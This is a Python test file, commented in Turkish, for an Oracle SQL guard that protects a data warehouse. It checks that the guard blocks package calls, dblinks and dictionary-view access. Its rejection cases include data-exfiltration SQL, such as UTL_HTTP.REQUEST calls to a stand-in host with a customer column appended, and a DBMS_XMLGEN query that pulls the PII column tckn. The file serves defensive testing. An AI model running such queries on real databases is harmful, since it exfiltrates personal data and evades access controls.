"""Oracle lehçesine özgü guard açıkları (PR #27'nin kapsam dışı bulguları 1-3). Veritabanı gerektirmez.

  1. Paket / şema nitelikli fonksiyonlar (DBMS_*, UTL_*, kullanıcı paketleri): sqlglot bunları
     Dot(paket, Anonymous(fonksiyon)) olarak ayrıştırır; yasak listesi yalnızca son ada bakıyordu.
     Parantezsiz çağrılar (DBMS_RANDOM.RANDOM) kolon gibi ayrıştırılır.
  2. tablo@dblink: bağlantı adı tablo adının (ya da alias'ın) içinde kalıyor, şema denetimi görmüyordu.
  3. Şemasız adlar: Oracle bunları önce geçerli şemada, bulamazsa genel eş anlamlılarda (public
     synonym: ALL_TABLES -> SYS.ALL_TABLES) çözer; guard ise varsayılan şemada sayıyordu.
"""
import re

import pytest
import sqlglot

from conftest import PII_PATTERNS
from dwh_guard.audit import CLIENT_SCHEMAS
from dwh_guard.config import Config
from dwh_guard.guard import GuardViolation, SqlGuard
from test_validate_compile import call, make_cfg, oracle_setup


def guard(dialect: str = "oracle", schemas=("dwh",), default="dwh", **kw) -> SqlGuard:
    return SqlGuard(dialect, PII_PATTERNS, ["dwh.musteri.notlar"], list(schemas), default, **kw)


def rejected(sql: str, why: str, g: SqlGuard | None = None) -> None:
    with pytest.raises(GuardViolation) as ei:
        (g or guard()).check(sql)
    assert re.search(why, str(ei.value)), str(ei.value)


def explain_rejected(sql: str, why: str) -> None:
    with pytest.raises(GuardViolation) as ei:
        guard().check_explain_safety(sqlglot.parse_one(sql, read="oracle"))
    assert re.search(why, str(ei.value)), str(ei.value)


# ====================================================================================
# 1. Paket / şema nitelikli fonksiyonlar
# ====================================================================================
QUALIFIED_CALLS = [
    "SELECT MAX(DBMS_RANDOM.VALUE(1, 10)) AS r FROM dwh.musteri",
    "SELECT MAX(DBMS_RANDOM.VALUE) AS r FROM dual",             # parantezsiz; sqlglot Rand düğümü üretir
    "SELECT MAX(LENGTH(UTL_HTTP.REQUEST('http://example.invalid/'))) AS l FROM dual",
    "SELECT MAX(UTL_HTTP.REQUEST('http://example.invalid/' || sehir)) FROM dwh.musteri",
    "SELECT MAX(DBMS_LOB.SUBSTR(sehir, 10, 1)) FROM dwh.musteri",
    # DBMS_XMLGEN.GETXML metin olarak verilen SORGUYU çalıştırır: guard'ın tamamını atlatır
    "SELECT MAX(LENGTH(DBMS_XMLGEN.GETXML('SELECT tckn FROM dwh.musteri'))) AS l FROM dual",
    "SELECT COUNT(*) FROM dwh.musteri WHERE sehir = UTL_INADDR.GET_HOST_ADDRESS('example.invalid')",
    "SELECT MAX(SYS.DBMS_RANDOM.VALUE(1, 2)) FROM dwh.musteri",     # şema.paket.fonksiyon
    "SELECT SUM(DBMS_UTILITY.GET_HASH_VALUE(sehir, 0, 1024)) AS h FROM dwh.musteri",
    "SELECT MAX(dwh.pkg_dq.temizle(sehir)) FROM dwh.musteri",        # kullanıcı paketi: varsayılan ret
    "SELECT MAX(dwh.temizle(sehir)) FROM dwh.musteri",               # şema nitelikli tekil fonksiyon
    "SELECT MAX(pkg_dq.temizle(sehir)) FROM dwh.musteri",
    "SELECT MAX(XMLTYPE('<a/>').getStringVal()) FROM dual",          # nesne metodu
    "WITH d AS (SELECT UTL_RAW.CAST_TO_RAW(sehir) AS h FROM dwh.musteri) SELECT COUNT(h) FROM d",
]


@pytest.mark.parametrize("sql", QUALIFIED_CALLS)
def test_qualified_function_calls_rejected(sql):
    rejected(sql, "[Nn]itelikli fonksiyon|Fonksiyon izinli değil")


PARENLESS_PACKAGE_MEMBERS = [
    # Oracle parametresiz fonksiyonu parantezsiz çağırır; sqlglot bunu kolon başvurusu sayar
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = DBMS_RANDOM.RANDOM",
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = SYS.DBMS_RANDOM.RANDOM",
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = DBMS_UTILITY.GET_TIME",
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = pkg_dq.sabit",
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = dwh.pkg_dq.sabit",
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = dwh.sira.NEXTVAL",   # sıra: yan etkili
    "SELECT MAX(sira.CURRVAL) FROM dwh.musteri",
    # alias başka bir kapsamda tanımlı: dış sorgudaki dbms_random paket olarak çözülür
    "SELECT COUNT(*) FROM dwh.musteri m WHERE m.musteri_id = dbms_random.random "
    "AND EXISTS (SELECT 1 FROM dwh.siparis dbms_random)",
    # türetilmiş tablo (LATERAL değil) kardeş alias'ı göremez: pkg_dq.sabit pakete çözülür
    "SELECT COUNT(*) FROM dwh.musteri pkg_dq, (SELECT pkg_dq.sabit AS c FROM dual) x",
    # CTE gövdesi dış sorgunun alias'ını göremez
    "WITH d AS (SELECT pkg_dq.sabit AS c FROM dual) SELECT COUNT(d.c) FROM d, dwh.musteri pkg_dq",
]


@pytest.mark.parametrize("sql", PARENLESS_PACKAGE_MEMBERS)
def test_parenless_package_members_rejected(sql):
    rejected(sql, "Paket üyesi|niteleyicisi")


QUALIFIED_COLUMNS_STILL_ALLOWED = [
    "SELECT COUNT(m.tckn) AS n FROM dwh.musteri m JOIN dwh.siparis s ON s.musteri_id = m.musteri_id",
    "SELECT MAX(musteri.sehir) AS s FROM dwh.musteri",
    "SELECT COUNT(dwh.musteri.musteri_id) AS n FROM dwh.musteri",
    "SELECT COUNT(musteri.musteri_id) AS n FROM musteri",
    "SELECT COUNT(dwh.musteri.musteri_id) AS n FROM musteri",
    "SELECT COUNT(*) AS n FROM dwh.musteri m WHERE NOT EXISTS "
    "(SELECT 1 FROM dwh.siparis s WHERE s.musteri_id = m.musteri_id)",
    "SELECT COUNT(*) AS n FROM dwh.siparis s LEFT JOIN dwh.musteri m ON m.musteri_id = s.musteri_id "
    "WHERE m.musteri_id IS NULL",
    "SELECT COUNT(*) AS n FROM dwh.musteri m, dwh.siparis s WHERE m.musteri_id = s.musteri_id (+)",
    "WITH d AS (SELECT m.tckn FROM dwh.musteri m GROUP BY m.tckn HAVING COUNT(*) > 1) "
    "SELECT COUNT(d.tckn) AS tekrar FROM d",
    "SELECT COUNT(x.c) AS n FROM (SELECT m.musteri_id AS c FROM dwh.musteri m) x",
    "SELECT COUNT(*) AS n FROM dwh.musteri m, LATERAL (SELECT s.tutar FROM dwh.siparis s "
    "WHERE s.musteri_id = m.musteri_id) l WHERE l.tutar > 0",
    "SELECT MAX((SELECT COUNT(*) FROM dwh.siparis s WHERE s.tutar > 0) - (SELECT COUNT(*) FROM dwh.musteri m "
    "WHERE m.sehir IS NULL)) AS fark FROM dual",
    "SELECT COUNT(*) AS n FROM dwh.musteri m WHERE m.ROWID IS NOT NULL AND ROWNUM <= 5",
    "SELECT MAX(NVL(s.tutar, 0)) AS m, COUNT(DISTINCT s.musteri_id) AS k FROM dwh.siparis s "
    "WHERE s.siparis_tarihi > SYSDATE - 30",
    "SELECT COUNT(*) AS n FROM dwh.musteri m PIVOT (COUNT(m.musteri_id) FOR sehir IN ('A' AS a)) p",
    "SELECT COUNT(*) AS n FROM (SELECT s.musteri_id, ROW_NUMBER() OVER (PARTITION BY s.musteri_id "
    "ORDER BY s.siparis_tarihi DESC) rn FROM dwh.siparis s) x WHERE x.rn = 1",
]


@pytest.mark.parametrize("sql", QUALIFIED_COLUMNS_STILL_ALLOWED)
def test_qualified_columns_still_allowed(sql):
    guard().check(sql)


def test_allow_list_admits_named_qualified_functions_only():
    g = guard(allowed_qualified_functions=["DWH.PKG_DQ.TEMIZLE", "dbms_lob.getlength"])
    g.check("SELECT MAX(dwh.pkg_dq.temizle(sehir)) AS s FROM dwh.musteri")
    g.check("SELECT MAX(DBMS_LOB.GETLENGTH(aciklama)) AS l FROM dwh.siparis")
    rejected("SELECT MAX(dwh.pkg_dq.baska(sehir)) FROM dwh.musteri", "[Nn]itelikli fonksiyon", g)
    rejected("SELECT MAX(pkg_dq.temizle(sehir)) FROM dwh.musteri", "[Nn]itelikli fonksiyon", g)  # tam ad şart
    rejected("SELECT MAX(DBMS_LOB.SUBSTR(aciklama, 5, 1)) FROM dwh.siparis", "[Nn]itelikli fonksiyon", g)
    # izin listesi PII kuralını gevşetmez
    rejected("SELECT MAX(dwh.pkg_dq.temizle(tckn)) FROM dwh.musteri", "PII", g)


def test_validate_path_rejects_system_packages_but_not_etl_packages():
    """validate_sql ifadeyi çalıştırmaz (DBMS_SQL.PARSE): ETL'in kendi paket çağrıları ve sıraları
    doğrulanabilir kalır, DBMS_*/UTL_* yasağı ise burada da (nitelikli yazımda) uygulanır."""
    for sql in ("INSERT INTO dwh.hedef (a) SELECT UTL_HTTP.REQUEST('http://example.invalid/') FROM dual",
                "INSERT INTO dwh.hedef (a) SELECT SYS.DBMS_RANDOM.VALUE(1, 2) FROM dual",
                "INSERT INTO dwh.hedef (a) SELECT DBMS_RANDOM.RANDOM FROM dual",
                "UPDATE dwh.hedef SET a = DBMS_LOB.SUBSTR(b, 1, 1)"):
        explain_rejected(sql, "Fonksiyon izinli değil|Paket üyesi")
    ok = sqlglot.parse_one(
        "INSERT INTO dwh.hedef (id, a) SELECT dwh.sira.NEXTVAL, dwh.pkg_etl.temizle(k.a) FROM dwh.kaynak k",
        read="oracle")
    guard().check_explain_safety(ok)


@pytest.mark.parametrize("dialect", ["postgres", "tsql", "trino", "sqlite"])
def test_qualified_call_rule_is_oracle_only(dialect):
    """Diğer lehçelerde nitelikli kolon serbest; şema nitelikli kullanıcı fonksiyonu (ör. T-SQL'de zorunlu
    dbo.f) #38'den beri run_check'te varsayılan olarak kapalı, database.allowed_functions ile açılır."""
    guard(dialect).check("SELECT COUNT(m.musteri_id) AS n FROM dwh.musteri m")
    sql = "SELECT MAX(dwh.temizle(sehir)) AS s FROM dwh.musteri"
    with pytest.raises(GuardViolation, match="allowed_functions"):
        guard(dialect).check(sql)
    SqlGuard(dialect, PII_PATTERNS, [], ["dwh"], "dwh", allowed_functions=["dwh.temizle"]).check(sql)
    guard(dialect).check_explain_safety(sqlglot.parse_one(sql, read=dialect))   # validate_sql: yalnızca yasak listesi


# ====================================================================================
# 2. Veritabanı bağlantıları (tablo@dblink)
# ====================================================================================
DBLINKS = [
    "SELECT COUNT(*) FROM dwh.musteri@uzak",
    "SELECT COUNT(*) FROM musteri@uzak",
    "SELECT COUNT(*) FROM dwh.musteri @uzak",             # boşluklu: sqlglot '@uzak'ı alias sayar
    'SELECT COUNT(*) FROM dwh."MUSTERI"@uzak',
    'SELECT COUNT(*) FROM dwh.musteri@"UZAK"',
    "SELECT COUNT(*) FROM dwh.musteri@uzak m JOIN dwh.siparis s ON s.musteri_id = m.musteri_id",
    "WITH d AS (SELECT musteri_id FROM dwh.musteri@uzak) SELECT COUNT(*) FROM d",
    "SELECT COUNT(*) AS n FROM dwh.musteri m WHERE EXISTS "
    "(SELECT 1 FROM dwh.siparis@uzak s WHERE s.musteri_id = m.musteri_id)",
    "SELECT MAX(temizle@uzak(sehir)) FROM dwh.musteri",   # uzak fonksiyon
    "SELECT COUNT(*) FROM dwh.musteri WHERE musteri_id = sira.NEXTVAL@uzak",
]


@pytest.mark.parametrize("sql", DBLINKS)
def test_dblink_rejected(sql):
    rejected(sql, "dblink")


def test_dblink_with_domain_reports_dblink():
    """Bu biçim düzeltmeden önce de reddediliyordu (alan adı parçaları katalog sayıldığı için); artık
    nedeni doğru bildirilir."""
    rejected("SELECT COUNT(*) FROM dwh.musteri@uzak.example.com m", "dblink")


@pytest.mark.parametrize("sql", ["SELECT COUNT(*) FROM hr.maas@uzak", "SELECT COUNT(*) FROM maas @uzak",
                                 "SELECT COUNT(*) FROM maas@uzak.example.com"])
def test_dblink_rejected_even_without_schema_restriction(sql):
    rejected(sql, "dblink", guard(schemas=(), default=None))


@pytest.mark.parametrize("sql", [
    "INSERT INTO dwh.hedef@uzak (a) SELECT 1 FROM dual",
    "INSERT INTO dwh.hedef (a) SELECT COUNT(*) FROM dwh.musteri @uzak",
    "DELETE FROM dwh.musteri@uzak",
    "UPDATE dwh.musteri@uzak SET sehir = 'x'",
])
def test_dblink_rejected_on_validate_path(sql):
    explain_rejected(sql, "dblink")


def test_at_sign_inside_literal_or_quoted_name_is_not_a_dblink():
    guard().check("SELECT COUNT(*) AS n FROM dwh.musteri WHERE sehir = 'a@b'")
    guard().check('SELECT COUNT("kod@eski") AS n FROM dwh.musteri')


# ====================================================================================
# 3. Şemasız adlar ve genel eş anlamlılar
# ====================================================================================
DICTIONARY_VIEWS = [
    "SELECT COUNT(*) FROM all_tables",
    "SELECT COUNT(*) FROM ALL_TAB_COLUMNS",
    "SELECT COUNT(*) FROM user_tab_columns",
    "SELECT COUNT(*) FROM all_users",
    "SELECT COUNT(*) FROM dba_users",
    "SELECT COUNT(*) FROM cdb_tables",
    'SELECT COUNT(*) FROM "ALL_TABLES"',
    "SELECT COUNT(*) FROM dict",
    "SELECT COUNT(*) FROM cat",
    "SELECT COUNT(*) FROM session_privs",
    "SELECT COUNT(*) FROM user_role_privs",
    "SELECT COUNT(*) FROM global_name",
    "SELECT MAX(LENGTH(owner)) FROM all_tables t WHERE t.table_name IS NOT NULL",
    "SELECT COUNT(*) FROM dwh.musteri m WHERE EXISTS (SELECT 1 FROM all_users u WHERE u.user_id = m.musteri_id)",
    # CTE adıyla gölgeleme: 'a' gövdesi kendinden SONRA tanımlanan all_tables CTE'sini göremez
    "WITH a AS (SELECT COUNT(*) AS c FROM all_tables), all_tables AS (SELECT 1 AS x FROM dual) "
    "SELECT MAX(c) FROM a",
    # CTE yalnızca iç sorguda tanımlı; ikinci alt sorgudaki all_users sözlük görünümüdür
    "WITH x AS (SELECT c FROM (WITH all_users AS (SELECT 1 AS c FROM dual) SELECT c FROM all_users)) "
    "SELECT COUNT(*) AS a, (SELECT COUNT(*) FROM all_users) AS b FROM x",
]


@pytest.mark.parametrize("sql", DICTIONARY_VIEWS)
def test_unqualified_dictionary_views_rejected(sql):
    rejected(sql, "sözlüğü")


def test_dictionary_views_rejected_with_token_schema_override():
    """Token bazlı RBAC (allowed_schemas_override) yolunda da aynı kural."""
    g = guard(schemas=(), default="dwh")
    tree = sqlglot.parse_one("SELECT COUNT(*) FROM all_tables", read="oracle")
    with pytest.raises(GuardViolation, match="sözlüğü"):
        g.check_tables(tree, {"dwh"})


def test_dictionary_views_rejected_on_validate_path():
    explain_rejected("INSERT INTO dwh.hedef (a) SELECT table_name FROM all_tables", "sözlüğü")


def test_unqualified_names_are_pinned_to_default_schema():
    """Şemasız ad, veritabanına varsayılan şemayla nitelenmiş olarak gider: guard'ın 'dwh.x' sayıp
    izin verdiği ad, Oracle tarafında bir genel eş anlamlıya (başka şemadaki tabloya) çözülemez."""
    g = guard()
    r = g.check("SELECT COUNT(*) AS n FROM musteri")
    assert r.sql == "SELECT COUNT(*) AS n FROM dwh.musteri" and r.tables == ["dwh.musteri"]
    # bilinmeyen ad da sabitlenir: HR.MAAS'a işaret eden genel eş anlamlı 'ik_maas' -> dwh.ik_maas (yok)
    assert g.check("SELECT COUNT(*) AS n FROM ik_maas").sql == "SELECT COUNT(*) AS n FROM dwh.ik_maas"
    j = g.check("SELECT COUNT(*) AS n FROM siparis s LEFT JOIN musteri m ON m.musteri_id = s.musteri_id")
    assert "FROM dwh.siparis s LEFT JOIN dwh.musteri m" in j.sql
    # validate_sql yolu: veritabanına giden ağaç da nitelenir
    tree = sqlglot.parse_one("INSERT INTO hedef (a) SELECT a FROM kaynak", read="oracle")
    g.check_explain_safety(tree)
    assert tree.sql(dialect="oracle") == "INSERT INTO dwh.hedef (a) SELECT a FROM dwh.kaynak"


def test_pinned_schema_is_written_unquoted():
    """C##DWH gibi adlar tırnaklanmaz: tırnaklı küçük harfli ad Oracle'da başka bir nesnedir."""
    g = guard(schemas=("c##dwh",), default="C##DWH")
    assert g.check("SELECT COUNT(*) AS n FROM musteri").sql == "SELECT COUNT(*) AS n FROM c##dwh.musteri"


def test_dual_cte_and_qualified_names_are_left_alone():
    g = guard()
    assert g.check("SELECT COUNT(*) AS n FROM dual").sql == "SELECT COUNT(*) AS n FROM dual"
    cte = "WITH d AS (SELECT musteri_id FROM dwh.musteri) SELECT COUNT(*) AS n FROM d"
    assert g.check(cte).sql == cte
    # kapsamdaki CTE sözlük görünümüyle aynı adı taşıyabilir: CTE kazanır
    g.check("WITH all_tables AS (SELECT musteri_id FROM dwh.musteri) SELECT COUNT(*) AS n FROM all_tables")
    g.check("WITH a AS (SELECT musteri_id FROM dwh.musteri), b AS (SELECT musteri_id FROM a) "
            "SELECT COUNT(*) AS n FROM b")
    # şemayla yazılan ad sözlük desenine takılmaz
    g.check("SELECT COUNT(*) AS n FROM dwh.user_segment")
    rejected("SELECT COUNT(*) FROM sys.all_tables", "Şema izinli değil")


def test_no_schema_restriction_keeps_unqualified_names_as_written():
    """allowed_schemas boşsa şema sınırı yoktur: sözlük görünümleri geçer, SQL yeniden yazılmaz."""
    g = guard(schemas=(), default="dwh")
    assert g.check("SELECT COUNT(*) AS n FROM all_tables").sql == "SELECT COUNT(*) AS n FROM all_tables"
    assert g.check("SELECT COUNT(*) AS n FROM musteri").sql == "SELECT COUNT(*) AS n FROM musteri"


@pytest.mark.parametrize("dialect", ["postgres", "tsql", "trino", "sqlite"])
def test_oracle_dictionary_names_are_ordinary_tables_elsewhere(dialect):
    """Oracle sözlük deseni başka lehçelerde uygulanmaz. (Şemasız adın nitelenmesi #37 ile PostgreSQL
    ve SQL Server'a da geldi: tests/test_unqualified_system_names.py.)"""
    assert guard(dialect).check("SELECT COUNT(*) AS n FROM user_segment").tables == ["dwh.user_segment"]
    assert guard(dialect).check("SELECT COUNT(*) AS n FROM all_tables").tables == ["dwh.all_tables"]


# ====================================================================================
# Sunucu düzeyi: reddedilen ifade veritabanına ulaşmaz; ayar yapılandırmadan guard'a geçer
# ====================================================================================
@pytest.mark.parametrize("sql", [
    "SELECT MAX(LENGTH(UTL_HTTP.REQUEST('http://example.invalid/'))) AS l FROM dual",
    "SELECT COUNT(*) AS n FROM dwh.musteri@uzak",
    "SELECT COUNT(*) AS n FROM all_tables",
])
def test_run_check_rejects_before_reaching_database(tmp_path, sql):
    cfg, db, eng = oracle_setup(tmp_path)
    r = call(cfg, db, "run_check", {"sql": sql})
    assert r["durum"] == "REDDEDILDI", r
    assert eng.log == []


@pytest.mark.parametrize("sql", [
    "INSERT INTO dwh.hedef (a) SELECT COUNT(*) FROM dwh.musteri@uzak",
    "INSERT INTO dwh.hedef (a) SELECT table_name FROM all_tables",
    "INSERT INTO dwh.hedef (a) SELECT UTL_HTTP.REQUEST('http://example.invalid/') FROM dual",
])
def test_validate_sql_rejects_before_reaching_database(tmp_path, sql):
    cfg, db, eng = oracle_setup(tmp_path)
    r = call(cfg, db, "validate_sql", {"sql": sql})
    assert r["durum"] == "REDDEDILDI", r
    assert eng.log == []


def test_run_check_sends_schema_qualified_sql(tmp_path):
    cfg, db, eng = oracle_setup(tmp_path)
    r = call(cfg, db, "run_check", {"sql": "SELECT COUNT(*) AS n FROM musteri"})
    assert r["durum"] == "OK", r
    assert eng.sent() == ["SELECT COUNT(*) AS n FROM dwh.musteri"]


def test_token_schema_restriction_also_pins_and_rejects(tmp_path):
    """Yapılandırmada allowed_schemas yok, şema sınırı yalnızca token'dan (RBAC) geliyor: sözlük
    görünümü yine reddedilir ve veritabanına giden SQL nitelenmiş olandır."""
    cfg, db, eng = oracle_setup(tmp_path, allowed_schemas=[], allow_all_schemas=True)
    reset = CLIENT_SCHEMAS.set(["dwh"])
    try:
        r = call(cfg, db, "run_check", {"sql": "SELECT COUNT(*) AS n FROM all_tables"})
        assert r["durum"] == "REDDEDILDI" and eng.log == [], r
        ok = call(cfg, db, "run_check", {"sql": "SELECT COUNT(*) AS n FROM musteri"})
        assert ok["durum"] == "OK" and ok["calistirilan_sql"] == "SELECT COUNT(*) AS n FROM dwh.musteri", ok
        assert eng.sent() == ["SELECT COUNT(*) AS n FROM dwh.musteri"]
    finally:
        CLIENT_SCHEMAS.reset(reset)


def test_allowed_qualified_functions_come_from_config(tmp_path):
    cfg, db, eng = oracle_setup(tmp_path, allowed_qualified_functions=["DWH.PKG_DQ.TEMIZLE"])
    assert cfg.allowed_qualified_functions == ["dwh.pkg_dq.temizle"]
    sql = "SELECT MAX(dwh.pkg_dq.temizle(sehir)) AS s FROM dwh.musteri"
    assert call(cfg, db, "run_check", {"sql": sql})["durum"] == "OK"
    assert eng.sent() == [sql]
    assert Config.load(tmp_path / "c.yaml").allowed_qualified_functions == ["dwh.pkg_dq.temizle"]
    plain = make_cfg(tmp_path, "sqlite://")
    assert plain.allowed_qualified_functions == []
